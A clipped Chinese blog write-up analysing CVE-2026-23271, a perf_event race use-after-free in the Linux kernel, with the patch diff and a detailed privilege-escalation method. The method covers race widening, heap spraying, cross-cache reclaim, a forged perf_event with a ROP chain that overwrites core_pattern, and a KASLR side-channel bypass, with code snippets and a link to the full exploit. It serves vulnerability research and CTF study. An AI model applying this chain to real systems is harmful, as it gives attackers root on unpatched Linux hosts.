---
title: bsauce
source: https://bsauce.github.io/2026/05/29/CVE-2026-23271/
source_host: bsauce.github.io
clip_date: 2026-12-09T10:41:08+08:00
trace_id: 8c9ba62d-6c37-4275-87d9-7d25bbb52d8a
content_hash: 24b1f9a282f0f612eeecf5e1ce8013c6aac12ae123f2070c1e310d548c7af6f5
status: synced
tags:
  - 内核
  - 漏洞分析
series: null
feed_source: bsauce·内核利用
ai_summary: CVE-2026-23271 是 perf_event 软件/tracepoint overflow 路径的竞态 UAF，利用 Taint/ID Oracle 与跨缓存 reclaim 稳定化为悬垂 FD，再经 stack pivot ROP 覆写 core_pattern 提权。
ai_summary_style: key-points
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 43175244-d011-8178-b3b2-c129b7d476ce
ioc:
  cves:
    - CVE-2023-4004
    - CVE-2023-4569
    - CVE-2026-23271
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> CVE-2026-23271 是 perf_event 软件/tracepoint overflow 路径的竞态 UAF，利用 Taint/ID Oracle 与跨缓存 reclaim 稳定化为悬垂 FD，再经 stack pivot ROP 覆写 core_pattern 提权。
> 
> - **漏洞成因：** `__perf_event_overflow()` 对软件/tracepoint 事件仅 `preempt_disable()` 而不关硬中断，与另一 CPU 上的 `perf_remove_from_context()`/`_free_event()` 并发；`atomic_long_inc_not_zero` 失败触发 `WARN_ON_ONCE` 后仍执行 `task_work_add`，返回用户态时 `perf_pending_task` 访问已释放事件。
> - **修复与影响面：** 补丁在 `perf_event_overflow()` 加 `lockdep_assert_irqs_disabled()`，在 `perf_swevent_event()` 加 `lockdep_assert_preemption_disabled()` 并 `guard(irqsave)` 后校验 `event->state != PERF_EVENT_STATE_ACTIVE`；影响 v2.6.31-rc1 至 v7.0-rc2，无需 Capability 与 User Namespace。
> - **竞态可靠性技巧：** 240 项 filter 表达式延长 `filter_match_preds()` 数微秒窗口，`futex_wait` 的 `schedule()` 提供 RCU 静默期，配合 `membarrier(MEMBARRIER_CMD_GLOBAL)` 加速宽限期；`/proc/sys/kernel/tainted` 第 9 位（512）作为成功 oracle。
> - **稳定化与定位：** 1024 个 spray 线程分 Phase A（立即）/Phase B（64 lane×500ns 错开）抢占 slot，使 `put_event` 误减事件 B 引用计数形成悬垂 FD；用 `ioctl(PERF_EVENT_IOC_ID)` 基线比对逐次分配事件 C 定位受害者。
> - **跨缓存与提权：** 排空 `perf_event_cache` slab 页经 cpu_partial 归还 buddy，用带 `(msg_idx<<32)|offset` 印章的 `msg_msgseg` reclaim；伪造 `destroy` 指向 `push rbx; pop rsp; pop rbp; ret`，ROP 调 `_copy_from_user` 写入 `|/proc/%P/fd/666 %P`，子进程崩溃后 memfd 以 root 执行并经 `pidfd_getfd` 接管终端。

## 【kernel exploit】CVE-2026-23271 perf_event竞态UAF漏洞-ROP提权

**影响版本**： [592903cdcbf6](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=592903cdcbf6) 引入，影响Linux-v2.6.31-rc1 - v7.0-rc2，7.0-rc2已修复。

注意，不需要Capability和用户命名空间。

**测试版本**：Linux-lts-6.12.69 [exploit及测试环境下载地址](https://github.com/bsauce/kernel-exploit-factory) —https://github.com/bsauce/kernel-exploit-factory

原作者测试的内核版本为 lts-6.12.69 / kernelCTF 环境。采用ROP覆写core_pattern提权。

**编译选项**：不需要 `CAP_NET_ADMIN` 权限和 User Namespace。

`CONFIG_PERF_EVENTS=y` - 漏洞模块

**CONFIG_BINFMT_MISC=y** （否则启动VM时报错）

在编译时将`.config` 中的 `CONFIG_E1000` 和 `CONFIG_E1000E` ，变更为=y。 [参考](https://blog.csdn.net/qq_16097611/article/details/104965045)

```c
$ wget https://mirrors.tuna.tsinghua.edu.cn/kernel/v6.x/linux-6.12.69.tar.xz
$ tar -xvf linux-6.12.69.tar.xz
# KASAN: 设置 make menuconfig 设置"Kernel hacking" ->"Memory Debugging" -> "KASan: runtime memory debugger"。
$ make -j32
$ make all
$ make modules
# 编译出的bzImage目录：/arch/x86/boot/bzImage。
```

**漏洞描述**： `kernel/events/` (perf子系统) 中存在竞态条件UAF漏洞。 `__perf_event_overflow()` 和 `perf_remove_from_context()` 之间存在竞态条件。对于软件/tracepoint驱动的perf事件，overflow处理仅禁用抢占（不关闭硬中断）。在该上下文中， `perf_event_release_kernel()` → `perf_remove_from_context()` 的清理路径可在另一个CPU上并发执行，使回调相关事件状态（例如 `event->pending_task` ）在overflow路径仍然使用时被释放，导致UAF。修复方案是在 `__perf_event_overflow()` 中增加适当的同步机制，确保overflow路径访问回调相关字段期间，释放路径不能并发推进。

**补丁**： [patch](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=c9bc1753b3cc41d0e01fbca7f035258b5f4db0ae)

-   `lockdep_assert_irqs_disabled()` - 硬件中断是否禁用，外部中断（鼠标、键盘、网卡等）
-   `lockdep_assert_preemption_disabled()` - 内核抢占是否禁用，内核调度器抢占当前线程

```rust
diff --git a/kernel/events/core.c b/kernel/events/core.c
index 22a0f405585b5..1f5699b339ec8 100644
--- a/kernel/events/core.c
+++ b/kernel/events/core.c
@@ -10777,6 +10777,13 @@ int perf_event_overflow(struct perf_event *event,
             struct perf_sample_data *data,
             struct pt_regs *regs)
 {
+    /*
+     * Entry point from hardware PMI, interrupts should be disabled here.
+     * This serializes us against perf_event_remove_from_context() in
+     * things like perf_event_release_kernel().
+     */
+    lockdep_assert_irqs_disabled();     // 检查当前CPU中断是否禁用，若未禁用则触发内核warning
+
     return __perf_event_overflow(event, 1, data, regs);
 }
 @@ -10853,6 +10860,19 @@ static void perf_swevent_event(struct perf_event *event, u64 nr,
 {
     struct hw_perf_event *hwc = &event->hw;
 
+    /*
+     * This is:
+     *   - software        preempt
+     *   - tracepoint    preempt
+     *   -   tp_target_task    irq (ctx->lock)
+     *   - uprobes        preempt/irq
+     *   - kprobes        preempt/irq
+     *   - hw_breakpoint    irq
+     *
+     * Any of these are sufficient to hold off RCU and thus ensure @event
+     * exists.
+     */
+    lockdep_assert_preemption_disabled();     // 检查内核抢占是否禁用，若未禁用则触发内核warning
     local64_add(nr, &event->count);
 
     if (!regs)
@@ -10861,6 +10881,16 @@ static void perf_swevent_event(struct perf_event *event, u64 nr,
     if (!is_sampling_event(event))
         return;
 
+    /*
+     * Serialize against event_function_call() IPIs like normal overflow
+     * event handling. Specifically, must not allow
+     * perf_event_release_kernel() -> perf_remove_from_context() to make
+     * progress and 'release' the event from under us.
+     */
+    guard(irqsave)();             // 进入代码区域时自动关中断并保存状态，退出return时（无论是因为正常结束还是出错返回）自动恢复中断，完全不需要开发者手动写 local_irq_restore 来收拾残局
+    if (event->state != PERF_EVENT_STATE_ACTIVE)     // 检查 perf_event 对象是否已被释放
+        return;
+
     if ((event->attr.sample_type & PERF_SAMPLE_PERIOD) && !event->attr.freq) {
         data->period = nr;
         return perf_swevent_overflow(event, 1, data, regs);
```

**保护机制**：KASLR/SMEP/SMAP/KPTI

**新方法**：

-   **Taint Oracle竞态成功检测**：利用 `WARN_ON_ONCE(!atomic_long_inc_not_zero(&event->refcount))` 触发的 `TAINT_WARN` bit（ `/proc/sys/kernel/tainted` 的第9位，值512），作为竞态成功的可靠oracle，无需依赖不稳定的时序判断。
-   **240-term Filter表达式延长竞态窗口**：构建 `(common_pid==-10||common_pid==-11||...||common_pid>=0)` 共240项的filter表达式，延长 `filter_match_preds()` 执行时间（~微秒级），显著增大refcount在WARN检查前归零的概率。
-   **futex_wait阻塞触发RCU静默期**：Worker线程进入 `futex_wait` → `schedule()` 提供RCU静默期(QS)，加速 `free_event_rcu` 回调执行；配合 `membarrier(MEMBARRIER_CMD_GLOBAL)` 主动加速RCU宽限期。
-   **ID Oracle受害者定位**：通过 `ioctl(PERF_EVENT_IOC_ID)` 读取每个spray事件B的内核唯一ID，逐次分配事件C后检测ID变化，精确定位被UAF释放的悬垂FD。
-   **跨缓存攻击 (perf_event_cache → buddy → msg_msgseg)**：释放perf_event所在slab页 → flush cpu_partial → 驱逐空slab返还buddy → msg_msgseg reclaim，实现对悬垂FD指向内存的完全控制。
-   **双段msg_msgseg喷洒策略**：由于 `perf_event` (0x520B) > `msg_msgseg` (0x400B)，伪造事件跨越两个seg；邻居段同时写入prev/next偏移，受害者段写精确偏移，确保payload正确拼接。
-   **core_pattern memfd提权链**：利用 `|` 前缀coredump特性，以内核root身份执行注入到 `fd 666` 的匿名memfd二进制，通过 `pidfd_getfd` 实现终端I/O劫持。

**利用总结**：

-   竞态（Worker线程触发tracepoint overflow路径，Closer线程并发 `close()` perf_event fd）触发 `WARN_ON_ONCE` ，refcount归零后 `task_work_add` 仍将已释放事件的 `pending_task` 添加到task_work列表。
-   通过 `/proc/sys/kernel/tainted` 轮询TAINT_WARN bit(512)检测竞态成功，1024个spray线程同步释放，用事件B占据事件A释放的slab slot。
-   futex_wait返回用户态时 `perf_pending_task` 执行 `put_event(事件B)` ，将事件B的refcount错误减为0，形成 **稳定的悬垂FD**。
-   ID Oracle逐次分配事件C探测ID变化，精确定位受害者；跨缓存攻击将 `perf_event_cache` slab页返还buddy后用 `msg_msgseg` reclaim。
-   ????? 印章编码 `(msg_idx << 32) | byte_offset` 通过 `ioctl(PERF_EVENT_IOC_ID)` 解码受害者消息队列索引和偏移。
-   伪造 `perf_event` ： `destroy` 字段指向 `push rbx; pop rsp; pop rbp; ret` （stack pivot gadget），ROP链调用 `_copy_from_user` 覆写 `core_pattern = "|/proc/%P/fd/666 %P"` 。
-   子进程崩溃触发coredump后内核以root权限执行memfd中的二进制， `pidfd_getfd` 接管终端I/O，完成提权。

## 0\. 详细利用步骤

-   **\[0\] 初始化：Slab堆布局 + perf_event创建 + 线程架构**
    
    -   **\[0-1\] 线程架构**：exploit使用 **五线程 + 一子进程** 协作：
        
        | 线程  | CPU | 功能  |
        | --- | --- | --- |
        | **T1 Worker** | CPU 0 | 创建tracepoint perf_event，触发overflow竞态，进入futex_wait阻塞 |
        | **T2 Control** | 默认  | 监控stop_threads标志，协调线程生命周期 |
        | **T3 Closer** | 默认  | 被动候补线程 (实际关闭由T1子线程完成) |
        | **T4 Sprayer** | CPU 1 | 预创建0x400个spray线程，等待WARNING gate后同步释放 |
        | **T5 Locator** | CPU 0 | 受害者识别→跨缓存攻击→ROP触发 |
        | **子进程crash()** | CPU 1 | 轮询core_pattern覆写状态，触发NULL deref crash提权 |
        
    -   **\[0-2\] Slab堆布局（ `tp_worker_thread()` ）**：
        
        -   预分配 `DRAIN_COUNT × 2 = 0x40` 个perf_event耗尽当前活跃slab。
        -   分配 `TOTAL_OBJS = (MIN_PARTIAL+PADDINGS+EVICT_SLABS) × OBJS_PER_SLAB = (5+11+12)×12 = 336` 个perf_event填充slab页。
    -   目标事件选择： `target_id = base_id + DRAIN_COUNT + (PADDINGS+1)*OBJS_PER_SLAB + 2` ，即第12个slab页内的第2个对象，确保前方有足够的slab页供跨缓存操作，后方有12个slab页用于驱逐。
        
    -   **\[0-3\] 消息队列创建**：预创建 `MSG_SPRAY_COUNT = 0x180` 个IPC消息队列，备用于后续 `msg_msgseg` 跨缓存回收。
        
    -   **\[0-4\] KASLR绕过**：基于Prefetch侧信道(flush+reload)扫描内核代码段映射地址，7次多数投票机制提升可靠性。结果缓存到 `/tmp/ktext` 。
        
    -   **\[0-5\] Fork提权子进程**：子进程通过 `memfd_create` + `sendfile` 将exploit二进制写入fd 666，循环轮询 `/proc/sys/kernel/core_pattern` 等待覆写成功。
        
-   **\[1\] 竞态条件触发与WARNING Oracle检测**
    
    T1内每轮尝试创建三个子线程（Worker、Closer、Hog），编排微秒级竞态：
    
    -   **\[1-1\] Worker子线程（CPU 0）**：
        -   创建tracepoint perf_event（ `type=PERF_TYPE_TRACEPOINT, config=577(sys_enter_futex), sigtrap=1, sample_period=1` ）。
        -   附加240-term filter表达式延长 `filter_match_preds()` 执行时间。
        -   通知Closer开始执行（发送 `start_close` 信号），执行 `futex_wait(&tp_futex_word, 0, timeout=2000ms)` ：
            -   进入内核态 → 触发 `sys_enter_futex` tracepoint → `perf_tp_event` → `perf_swevent_event` （240-term filter求值延长窗口） → `__perf_event_overflow` → `task_work_add(current, &event->pending_task, TWA_RESUME)` 。
            -   `futex_wait_setup` → `schedule()` 提供RCU静默期。
    -   **\[1-2\] Closer子线程（CPU 1, SCHED_FIFO prio 70）**：
        -   等待Worker发来的 `start_close` 信号。
        -   精确延迟后执行 `close(perf_event_fd)` → `perf_event_release_kernel` → `perf_remove_from_context()` & `put_event()` → refcount=0 → `_free_event()` → `call_rcu(free_event_rcu)` 。
        -   **Pre-wake Taint Poll** （最多20ms，步进100us）：轮询 `/proc/sys/kernel/tainted` ，检测 `TAINT_WARN` bit(512)。
        -   检测到WARNING后：CAS打开spray gate → 等待spray线程开始分配（最多30ms）→ 应用Profile预延迟（A:100ms / B:160ms）。
        -   **多级Wake策略**：第1次直接wake → 间隔50us重试最多10次 → 延迟800us grace → Late Taint Poll(50ms) → Extend wake(50ms) → Fallback修改futex_word=1。
    -   **\[1-3\] 双Profile容错**：Profile A（4000次尝试，100ms hold），Profile B（12000次尝试，160ms hold），逐轮递增。
        
    -   **\[1-4\] 竞态成功的四个必要时序约束**：
        -   T1: Worker获取事件引用 < Closer移除事件
        -   T2: `put_event()` refcount归零 < `WARN_ON_ONCE` 检查（240-term filter延长此窗口）
        -   T3: `free_event_rcu` RCU回调 < `perf_pending_task` task_work执行
        -   T4: Spray reclaim < `perf_pending_task` 执行
-   **\[2\] 堆喷Reclaim与UAF稳定化（悬垂FD形成）**
    
    -   **\[2-1\] Sprayer架构**：预创建 `SPRAY_B_COUNT = 0x400` 个线程，在 `pthread_barrier_t` 上同步等待；gate打开后间隔70ms同步释放。
        
    -   **\[2-2\] 分两阶段错开分配**：
        -   **Phase A** （前128个线程）：barrier释放后立即调用 `perf_event_open(PERF_COUNT_SW_CPU_CLOCK)` 。
        -   **Phase B** （剩余896个）：延迟 `base=1000ns + lane*500ns` （64个lane），最大延迟32.5us，覆盖更宽的RCU回收时间窗口。
    -   **\[2-3\] 悬垂FD形成过程**：
        -   事件B的某个实例占据了事件A释放的slab slot。
        -   Worker的 `futex_wait` 返回用户态， `task_work_run()` 执行 `perf_pending_task(event_A_ptr)` 。
        -   `put_event(event_A_ptr)` 实际操作事件B的refcount字段，refcount从1被错误减为0。
        -   `_free_event(事件B)` 通过RCU释放事件B内存，但Spray线程仍持有事件B的fd → **悬垂FD**。
-   **\[3\] 受害者定位（ID Oracle）**
    
    -   **\[3-1\] ID基线建立**：对所有 `SPRAY_B_COUNT=1024` 个spray_b事件，通过 `ioctl(PERF_EVENT_IOC_ID)` 记录内核分配的唯一ID（单调递增），要求至少64个有效基线。
        
    -   **\[3-2\] 逐次探测**：
        
        -   释放4个drain事件为探测事件C腾出slab空间。
        -   循环最多10轮，每轮分配最多128个事件C。
        -   每分配一个事件C后，重新读取所有事件B的ID；若某事件B的ID ≠ 基线ID → 该事件B是被覆盖的受害者。
    
    ```c
    for (int k = 0; k < SPRAY_C_COUNT; k++) {
        tmp_probe_fd = perf_event_open(...);  // 分配事件C
        for each spray_b_fds[i]:
            ioctl(spray_b_fds[i], PERF_EVENT_IOC_ID, &current_id);
            if (current_id != spray_b_ids[i]):  // ID变化!
                victim_perf_fd = spray_b_fds[i];  // 悬垂FD
                break;
    }
    ```
    
-   **\[4\] 跨缓存攻击（perf_event_cache → buddy → msg_msgseg）**
    
    -   注意： `perf_event` 大小为0x520从order-2 page取内存； `kmalloc-1k` 也从order-2 page取内存；kmalloc-4k从order-3 page取内存，所以要在0x400大小的 `msg_msgseg` 中伪造 `perf_event` 。
    -   **\[4-1\] 释放slab页**：关闭 `EMPTY_SLABS × OBJS_PER_SLAB` 内的total事件、覆盖受害者的事件C、附近ID的spray_b事件、最后一个slab内的total事件。
        
    -   **\[4-2\] Flush cpu_partial**：分配并立即释放32个flush事件，强制刷新活跃slab的cpu_partial列表。
        
    -   **\[4-3\] 驱逐空slab**：关闭 `EVICT_SLABS=12` 个slab末尾对象，驱动空slab页返还buddy分配器。
        
    -   **\[4-4\] RCU同步 + msg_msgseg reclaim**： `user_synchronize_rcu()` + `usleep(50000)` 确保slab页真正返还buddy；向 `MSG_SPRAY_COUNT=0x180` 个消息队列发送带印章的消息，利用 `msg_msgseg` 伪造 `event->ctx = core_pattern` （防止 close 时解引用 NULL ctx 崩溃），伪造 `event->parent = 0` (跳过 `put_event()` 中的 parent cleanup)。
        
    -   **\[4-5\] 印章编码**：每个 `msg_msgseg` payload的每个8字节位置填充 `(msg_idx << 32) | byte_offset` ，同时修补 `event->ctx = core_pattern_addr` 、 `event->parent = 0` 防止close路径崩溃。
-   **\[5\] ID Oracle读取 + ROP链构建与触发**
    
    -   **\[5-1\] 解码受害者位置**：
        
        ```c
        ioctl(victim_perf_fd, PERF_EVENT_IOC_ID, &id_val);
        victim_msg_idx = (id_val >> 32) - 1;       // 受害者消息队列索引
        id_offset_in_msg = (id_val & 0xFFFFFFFF);  // event->id在msg中的偏移
        ```
        
    -   **\[5-2\] 构建伪造perf_event**：
        
        | 字段  | 偏移  | 值   | 目的  |
        | --- | --- | --- | --- |
        | `ctx` | 0x228 | 0   | 跳过put_ctx/mutex_lock/perf_remove |
        | `rb` | 0x2d0 | 0   | 跳过ring_buffer_detach |
        | `pmu` | 0x098 | core_pattern_addr | 通过unaccount_event检查 |
        | `prog` | 0x400 | 0   | 跳过bpf_prog_put |
        | `cgrp` | 0x4f8 | 0   | 跳过cgroup cleanup |
        | `addr_filters` | 0x3a0 | 0   | 跳过addr_filters cleanup |
        | `refcount` | 0x238 | 1   | 确保put_event将refcount减为0触发\_free_event |
        | `destroy` | 0x3b8 | `push rbx; pop rsp; pop rbp; ret` | Stack Pivot入口 |
        
    -   **\[5-3\] ROP链（位于event+0x8）**：
        
        ```c
        // pop rdi; ret → rdi = &core_pattern
        rop.Add("pop_rdi_ret");
        rop.Add("core_pattern");
        // pop rsi; ret → rsi = &desired_core_pattern (用户空间)
        rop.Add("pop_rsi_ret");
        rop.Add((uint64_t)&desired_core_pattern);
        // pop rdx; pop rbx; pop rbp; ret → rdx = 22
        rop.Add("pop_rdx_rbx_rbp_ret");
        rop.Add(22);
        rop.Add(0);
        rop.Add(0);
        // _copy_from_user(core_pattern, userspace_str, 22) → 覆写core_pattern
        rop.Add("_copy_from_user");
        // pop rdi; ret → rdi = 0x10000
        rop.Add("pop_rdi_ret");
        rop.Add(0x10000ULL);
        // msleep(0x10000) → 冻结内核线程约4秒
        rop.Add("msleep");
        ```
        
    -   **\[5-4\] 双段喷洒策略**：
        -   释放受害者段前后window=16的邻居段（通过 `msgrcv` 消费消息）。
        -   Stage 2（邻居段，0x40次）：每个段同时写入 `victim_seg_rel - MSG_SEG_SIZE` 和 `victim_seg_rel + MSG_SEG_SIZE` 两个偏移。
        -   释放受害者段。
        -   Stage 3（受害者段，0x20次）：写入精确偏移 `victim_seg_rel_to_event` 。
    -   **\[5-5\] 触发ROP**： `close(victim_perf_fd)` → `perf_release()` → `_free_event()` → `event->destroy(event)` → Stack Pivot → ROP链执行 → `core_pattern` 被覆写为 `"|/proc/%P/fd/666 %P"` → `msleep` 冻结。
-   **\[6\] 触发提权：crash子进程 + core_pattern执行链**
    
    -   **崩溃子进程（ `crash()` ）**：
        -   `memfd_create("", 0)` 创建匿名内存文件；
        -   `sendfile(memfd, /proc/self/exe, 0, 0xffffffff)` 将自身可执行文件写入memfd；
        -   `dup2(memfd, 666)` 将memfd绑定到fd 666；
        -   轮询 `check_core()` 等待 `core_pattern` 被覆写成功；
        -   `*(size_t*)0 = 0` ：写NULL地址触发 `SIGSEGV` ，内核以root身份执行 `core_pattern` 中的程序。
    -   **root执行分支（ `main()` 中 `argc > 1` ）**：内核调用 `|/proc/%P/fd/666 %P` 时传入 `argv[1] = 崩溃进程PID` ：
        -   `pidfd_open(pid)` + `pidfd_getfd(pfd, 0/1/2)` 继承崩溃进程的 stdin/stdout/stderr；
        -   `system("cat /flag")` 读取flag；
        -   `system("echo o>/proc/sysrq-trigger")` 重启系统。
-   **\[附\] KASLR绕过（flush+reload侧信道）**
    
    -   **Intel版本** （ `#define KASLR_BYPASS_INTEL` ）：扫描 `[0xffffffff81000000, 0xffffffffD0000000)` ，步长16MB，16轮采样取最小时延找缓存命中点，7次独立采样Boyer-Moore多数投票。
    -   **通用版本** （默认）：扫描 `[0xffffffff81000000, 0xffffffffc0000000)` ，步长2MB，大小为11的滑动窗口总时延最大区域，7次独立采样投票。
    -   结果缓存到 `/tmp/ktext` ，支持 `--vuln-trigger` 跳过KASLR绕过。

## 1\. 漏洞分析

### 1-1. perf_event子系统介绍

**简介**：Linux 内核的 perf_event 子系统（ `kernel/events/` ）提供硬件/软件性能计数器与 tracepoint 事件监控能力。用户态通过 `perf_event_open()` 系统调用创建事件，内核在事件 overflow 时可通过 `task_work` 机制向进程投递信号（如 `SIGTRAP` ）。

#### （1）核心功能与工作原理

当用户态创建一个带 `sigtrap=1` 的 tracepoint 类型 perf_event 时：

1.  **创建事件**： `perf_event_open(type=PERF_TYPE_TRACEPOINT, config=577, sigtrap=1, sample_period=1)` 创建监控 `sys_enter_futex` 系统调用入口的事件。
2.  **触发overflow**：进程执行 `futex_wait` 系统调用，内核在 `syscall_trace_enter()` 中触发 tracepoint → `perf_tp_event()` 遍历事件列表 → `__perf_event_overflow()` 处理overflow。
3.  **注册task_work**： `__perf_event_overflow()` 调用 `task_work_add(current, &event->pending_task, TWA_RESUME)` 将 `perf_pending_task` 注册为回调。
4.  **投递信号**：进程返回用户态时， `task_work_run()` 执行 `perf_pending_task` 回调。

#### （2）关键数据结构

```c
// perf_event 结构体 (0x520 字节, perf_event_cache slab)
struct perf_event {
    // ... (大量字段)
    struct pmu              *pmu;           // 偏移 0x098
    struct perf_event_context *ctx;         // 偏移 0x228
    atomic_long_t           refcount;       // 偏移 0x238
    struct perf_event       *parent;        // 偏移 0x280
    struct perf_buffer      *rb;            // 偏移 0x2d0
    struct perf_addr_filters_head addr_filters; // 偏移 0x3a0
    void                    (*destroy)(struct perf_event *); // 偏移 0x3b8
    u64                     id;             // 偏移 0x3d8
    struct bpf_prog         *prog;          // 偏移 0x400
    struct perf_cgroup      *cgrp;          // 偏移 0x4f8
    // ...
};
// 总大小: 0x520 字节, 位于 perf_event_cache slab (kmalloc-4k)
// 每个 slab 页容纳 12 个 perf_event 对象
```

#### （3）软件/tracepoint事件与硬件事件的关键区别

| 特性  | 硬件 PMU 事件 | 软件/Tracepoint 事件 |
| --- | --- | --- |
| Overflow 上下文 | **NMI (不可屏蔽中断)** | 仅 **preempt_disable()** |
| 硬中断状态 | 关闭  | **开启** |
| 跨 CPU 并发安全性 | NMI 天然互斥 | **无保护，可并发** |
| RCU 回调执行 | 被阻塞 | **可正常执行** |

正是软件事件overflow路径中硬中断不关闭这一特性，使得RCU回调能在另一个CPU上被处理，从而产生竞态条件。

### 1-2. 漏洞原理

**调用链（overflow路径）**：通过 `futex_wait` 系统调用来触发

-   `syscall_trace_enter()` → `perf_syscall_enter()` → `perf_trace_buf_submit()` → `perf_tp_event()` → `perf_swevent_event()` → `perf_swevent_overflow()` → `__perf_event_overflow()`

**调用链（释放路径）**：

-   `close(perf_event_fd)` → `perf_event_release_kernel()` → `perf_remove_from_context()` & `put_event()` → `_free_event()` → `call_rcu(&event->rcu_head, free_event_rcu)`

**漏洞分析**：当两条路径在不同CPU上并发执行时，存在以下竞态：

1.  **CPU 0（Worker）**： `perf_tp_event()` 遍历事件列表，找到事件A；进入 `perf_swevent_event()` ，240-term filter表达式求值延长执行时间。
2.  **CPU 1（Closer）**： `perf_remove_from_context()` 将事件A从列表移除； `put_event()` 将refcount减至0； `_free_event()` → `call_rcu(free_event_rcu)` 延迟释放。
3.  **CPU 0（Worker）**： `__perf_event_overflow()` 中 `atomic_long_inc_not_zero(&event->refcount)` 失败（refcount已为0）， `WARN_ON_ONCE` 触发，但 `task_work_add(current, &event->pending_task, TWA_RESUME)` **仍然执行**，将已释放事件A的pending_task添加到task_work列表。
4.  **RCU回调**：Worker进入 `futex_wait` → `schedule()` 提供RCU quiet state → `free_event_rcu` 执行，事件A内存返还slab。
5.  **返回用户态**： `task_work_run()` → `perf_pending_task(event_A)` → **UAF！**

```c
// kernel/events/core.c - __perf_event_overflow()
static int __perf_event_overflow(struct perf_event *event,
                                  int throttle, struct perf_sample_data *data,
                                  struct pt_regs *regs)
{
    ...
    if (event->attr.sigtrap) {
        // [1] 尝试增加引用计数
        // 如果 refcount 已经为 0（被 Closer 线程减至 0），inc_not_zero 失败
        WARN_ON_ONCE(!atomic_long_inc_not_zero(&event->refcount));
        // ^^^ WARNING 触发! 设置 TAINT_WARN bit

        // [2] 尽管 refcount 为 0（event 正在被释放），task_work_add 仍然执行！
        // 将 pending_task 添加到当前进程的 task_work 列表
        task_work_add(current, &event->pending_task, TWA_RESUME);
        // → 进程返回用户态时执行 perf_pending_task → UAF
    }
    ...
}
```

#### 竞态时序图

```
CPU 0 (Worker)                    CPU 1 (Closer)                  RCU/调度
   ==============                    ==============                  ========

[1] perf_tp_event:
    在事件列表中找到事件 A
    进入 perf_swevent_event

[2] 240-term filter 匹配
    (延长 ~微秒级窗口)            [a] perf_remove_from_context
                                     移除事件 A (但 CPU 0 已获取引用)

                                [b] put_event → refcount = 0
                                    _free_event → call_rcu
                                        |
                                        v
[3] __perf_event_overflow
    WARN_ON_ONCE(!atomic_
      long_inc_not_zero(
        &event->refcount))
    → WARNING 触发!
    task_work_add 仍然添加
    event->pending_task

[4] 进入 futex_wait 队列
    schedule() ← 提供 RCU                        →→→ free_event_rcu 执行
    静默期 (QS)                            事件 A 归还 slab

                                                            Spray: 事件 B 占据事件 A 的 slot

[5] futex_wait 返回用户态
    task_work_run:
    perf_pending_task(event A)
    → event A 已被释放/被事件 B 占据 → UAF!
```

### 1-3. 竞态窗口扩展技术

#### （1）240-term Filter表达式

**内核调用链**： `perf_tp_event()` -> `perf_tp_event_match()` -> `perf_tp_filter_match()` -> `filter_match_preds()`

exploit使用 `tp_build_filter_expr(240)` 生成的filter：

```
(common_pid==-10||common_pid==-11||...||common_pid>=0)
```

内核在 `perf_swevent_event()` 中调用 `filter_match_preds()` 逐项求值该表达式。240项的求值产生约数微秒的计算时间，显著增大了 `T_put_event(cpu1) < T_WARN_ON_ONCE(cpu0)` 的命中概率。

#### （2）futex_wait阻塞触发RCU静默期

Worker线程触发tracepoint后执行 `FUTEX_WAIT` ，进入 `schedule()` 。在非抢占式RCU下，每次 `schedule()` 调用都是一个RCU quiet state，驱动RCU宽限期前推，使 `call_rcu(free_event_rcu)` 的回调在Worker返回用户态前执行。exploit额外在Closer和Sprayer线程中多次调用 `user_synchronize_rcu()` （ `membarrier(MEMBARRIER_CMD_GLOBAL)` ）加速RCU宽限期。

#### （3）Taint Oracle

`WARN_ON_ONCE` 触发时，内核调用链为：

```c
__warn() → add_taint(TAINT_WARN) → set_bit(TAINT_WARN_BIT, &tainted_mask)     // #define TAINT_WARN            9
```

用户态通过 `tp_read_kernel_tainted()` 读取 `/proc/sys/kernel/tainted` ，检查 `tainted & 512L` ，精确检测竞态成功。

```c
// kernel/panic.c
void __warn(const char *file, int line, void *caller, unsigned taint, 
            struct pt_regs *regs, struct warn_args *args)
{
    // ... 打印警告信息 ...
    
    if (taint)
        add_taint(taint, LOCKDEP_STILL_OK);         // 设置 tainted_mask 的第 TAINT_WARN_BIT 位
    
    // ... 其他处理 ...
}
// 当 WARN_ON_ONCE 中的条件为真时，默认传入 TAINT_WARN
// include/linux/kernel.h
#define WARN_ON_ONCE(condition) ({                       \
    static bool __section(".data.once") __warned;        \
    int __ret_warn_once = !!(condition);                 \
    if (unlikely(__ret_warn_once && !__warned)) {        \
        __warned = true;                                 \
        WARN_ON(1);  // 最终调用 __warn(TAINT_WARN)      \
    }                                                    \
    unlikely(__ret_warn_once);                           \
})
```

## 2\. 利用思路

**总体流程**：

```
竞态触发 WARNING (Taint Oracle 检测)
    → 堆喷 1024 个事件 B 占据释放 slot
        → UAF → 悬垂 FD 形成
            → ID Oracle 定位受害者
                → 跨缓存攻击: perf_event_cache → buddy → msg_msgseg reclaim
                    → 印章解码受害者位置
                        → 伪造 perf_event + ROP 链
                            → close(victim_fd) 触发 stack pivot → ROP
                                → _copy_from_user 覆写 core_pattern
                                    → 子进程 crash → 内核 root 执行 memfd → 提权
```

### 2-1. 竞态触发与WARNING Oracle

**核心问题**：如何可靠检测微秒级的竞态是否成功？

**原理**：当 `__perf_event_overflow()` 中 `atomic_long_inc_not_zero(&event->refcount)` 因refcount已为0而失败时， `WARN_ON_ONCE` 触发，内核设置 `TAINT_WARN` bit。用户态通过轮询 `/proc/sys/kernel/tainted` 精确检测。

```c
// 竞态尝试循环
for (round = 1; round <= 2; round++) {
    for (attempt = 1; attempt <= tries_per_round; attempt++) {
        tp_read_kernel_tainted(&taint_before);   // 记录尝试前 taint 状态
        tp_run_one_attempt();                     // 执行一次竞态尝试
        tp_read_kernel_tainted(&taint_after);     // 记录尝试后 taint 状态
        if (!before_warn && after_warn) {         // TAINT_WARN 从 0→1
            // WARNING 命中 → 打开 spray gate
            break;
        }
    }
}
```

### 2-2. 堆喷Reclaim与悬垂FD形成

**核心问题**：如何将微秒级瞬时UAF转化为稳定的、可复用的悬垂文件描述符？

**原理**：

1.  WARNING gate打开后，1024个预创建spray线程通过 `pthread_barrier_t` 同步释放。
2.  Phase A（前128个）立即分配，Phase B（后896个）错开延迟（500ns步进），覆盖RCU回收窗口。
